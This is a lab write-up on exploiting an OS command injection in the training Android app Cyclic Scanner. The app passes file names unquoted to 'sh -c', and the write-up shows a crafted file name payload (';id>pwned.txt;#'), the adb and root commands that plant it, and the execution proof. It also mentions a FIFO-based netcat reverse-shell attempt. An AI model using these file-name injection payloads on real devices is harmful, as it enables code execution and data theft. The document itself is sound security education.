# Cyclic Scanner Writeup

**Difficulty:** Medium
**Target:** Android app com.mobilehackinglab.cyclicscanner, running on a local Android emulator (emu64x)
**Objective:** Achieve remote code execution through a vulnerable Android service.

---

## Setup and Static Analysis

The APK was installed on the emulator with adb:

    adb install com.mobilehackinglab.cyclicscanner.apk

The APK was decompiled with jadx to read the Java source or you could use jadx-gui:

    jadx -d ~/Downloads/jadx_out ~/Downloads/com.mobilehackinglab.cyclicscanner.apk

The manifest defines the attack surface:

    <uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <uses-permission android:name="android.permission.INTERNET"/>
    <application android:debuggable="true" ...>
    <activity android:name=".MainActivity" android:exported="true"> ... </activity>
    <service android:name=".scanner.ScanService" android:exported="false"/>

![alt text](image.png)

`MainActivity` is the exported launcher activity. `ScanService` is declared with `android:exported="false"`, so other apps cannot start it directly through `am startservice`. The app is marked `android:debuggable="true"`, which later allows `run-as` checks.

Three classes matter: `MainActivity`, `ScanService`, and `ScanEngine`.

## Service Behaviour

`MainActivity` has a switch. Turning it on calls `startForegroundService()` on `ScanService`. Once enabled, the switch cannot be turned off: the code resets it to checked and shows "Scan service cannot be stopped".

`ScanService` runs a scan loop on a background `HandlerThread`. Each pass walks the entire external storage directory and passes every readable regular file to `ScanEngine.scanFile()`:

    File externalStorageDirectory = Environment.getExternalStorageDirectory();
    Sequence $this$forEach$iv = FilesKt.walk$default(externalStorageDirectory, null, 1, null);
    for (Object element$iv : $this$forEach$iv) {
        File file = (File) element$iv;
        if (file.canRead() && file.isFile()) {
            boolean safe = ScanEngine.INSTANCE.scanFile(file);
            ...
        }
    }

The next pass is scheduled with `sendMessageDelayed(..., SCAN_INTERVAL)` only after the current pass finishes. `SCAN_INTERVAL` is 6000 ms, so this is the gap between passes, not a fixed period. Each call to `onStartCommand()` also queues a new message, so starting the service more than once adds parallel scan loops on the same handler thread.

The `walk` call is recursive, so any file under `/sdcard` is reached, including files in subdirectories such as `Download`, `DCIM`, and `Documents`. The `canRead()` check gates the scan, so a payload file must be readable by the app process. On Android 11+ external storage is a FUSE mount and ownership is fixed by the creator; `chown` from root is silently ignored. A file must therefore be created with an app-readable mode, such as `660` with a group the app belongs to, or `666`.

## Vulnerability: OS Command Injection Through File Names

`ScanEngine.scanFile()` computes a SHA-1 hash of each file by building a shell command as a string and running it with `sh`:

    String command = "toybox sha1sum " + file.getAbsolutePath();
    Process process = new ProcessBuilder(new String[0])
            .command("sh", "-c", command)
            .directory(Environment.getExternalStorageDirectory())
            .redirectErrorStream(true)
            .start();

![alt text](image-1.png)

The absolute path is concatenated into the command without quoting or escaping. The shell treats `;`, `|`, `&`, `$()`, and backticks as syntax, so any of them in a file name runs as shell code. The working directory is set to `Environment.getExternalStorageDirectory()`, which is `/sdcard`, so a relative redirect in the payload writes to `/sdcard/`, not to the directory where the payload file lives.

The process output is only compared against a list of known EICAR hashes, and that comparison happens after the command has already run. The injected code therefore executes regardless of the scan result.

The input is a file name, so the attacker needs no access to the app or to its private data. Any file with a crafted name that lands in shared storage is processed by the scanner. Likely delivery paths include downloads, messaging apps, and file sharing.

## Exploitation

A file name cannot contain `/`. The payload must therefore use a relative redirect. The scanner runs `sh` with the external storage root as its working directory, so a relative redirect writes to `/sdcard/`, not to `/sdcard/Download/`.

The payload file name is:

    ;id>pwned.txt;#

The file must be created as root because the `shell` user is denied creating names containing `;` in `/sdcard` on Android 11+. It also must be readable by the app process. Commands run in a root shell on the device:

    adb shell
    su
    cd /sdcard/Download
    touch ';id>pwned.txt;#'
    chown u0_a149:u0_a149 ';id>pwned.txt;#'
    chmod 660 ';id>pwned.txt;#'
    exit
    exit

The file has no slash in its name and sits directly in `/sdcard/Download`. When the scanner reaches it, it builds:

    sh -c "toybox sha1sum /sdcard/Download/;id>pwned.txt;#"

The shell parses it as three statements:

1. `toybox sha1sum /sdcard/Download/` runs and fails harmlessly on a directory.
2. `id>pwned.txt` runs and writes its output to `pwned.txt` in the working directory, which is `/sdcard`.
3. `#` starts a comment, so the remaining text is ignored.

An early attempt used a name containing slashes, such as `/sdcard/Download/poc;id>/sdcard/Download/pwned.txt;.txt`. adb rejected it with "Operation not permitted" because the slashes were read as directory separators, producing a directory named `poc;id>` and no final file. The name must be a single path component with no `/`.

On the device, grant "All files access" to the app when prompted, then turn on the service switch in `MainActivity`. The scanner runs its first pass immediately and continues every few seconds. Confirm the loop is active:

    adb logcat -s System.out | grep -E "starting file scan|finished file scan"

Output shows a new pair roughly every six seconds:

    12-04 20:56:54.955 I System.out: starting file scan...
    12-04 20:56:55.375 I System.out: finished file scan!
    12-04 20:57:01.428 I System.out: starting file scan...
    12-04 20:57:01.570 I System.out: finished file scan!

Wait for one full pass, then read the output file:

    adb shell 'for i in $(seq 1 15); do [ -f /sdcard/pwned.txt ] && cat /sdcard/pwned.txt && break; sleep 1; done'

The output was:

    uid=10149(u0_a149) gid=10149(u0_a149) groups=10149(u0_a149),3003(inet),9997(everybody),20149(u0_a149_cache),50149(all_a149) context=u:r:untrusted_app_32:s0:c149,c256,c512,c768

![alt text](image-2.png)

The UID `u0_a149` is the Cyclic Scanner app's UID, and the SELinux context is `untrusted_app`. The injected command ran inside the app's sandbox, not as the shell user. The `inet` group confirms the app holds `INTERNET`. Earlier files were owned by `u0_a133`, the UID from a previous install; the UID changes on reinstall, so the current value is the one that matters.

As an additional check, the debuggable flag allows a shell as the app's UID:

    adb shell run-as com.mobilehackinglab.cyclicscanner id

This reports the same UID, confirming that the app's context is the one the injected command runs in.

A reverse shell was also attempted. A script was placed at `/sdcard/r` and a filename `;sh$IFSr;#` was created to call it. The FIFO-based payload used `mkfifo` in the app's private directory and piped through `toybox nc`. This path is not part of the primary proof and is optional. The flat `id>pwned.txt` payload is the reliable, repeatable demonstration.

## Impact

The injected command runs with the permissions of the Cyclic Scanner process. That process holds `MANAGE_EXTERNAL_STORAGE`, so an attacker gets full read and write access to shared storage and can run arbitrary shell commands inside the app's sandbox. The `INTERNET` permission allows exfiltration from the same payload.

The attack requires a file with a crafted name to reach the device, and the victim must have turned on the scanner switch once. After that, the scanner processes the file on its next pass. The app cannot be stopped from its own UI once the service is on.

## Flags

The lab uses no flag string. The proof of exploitation is the `id` output written by the injected command:

    uid=10149(u0_a149) ... context=u:r:untrusted_app_32:s0:c149,c256,c512,c768

This confirms arbitrary code execution in the context of the target application, triggered entirely by a filename placed in shared storage.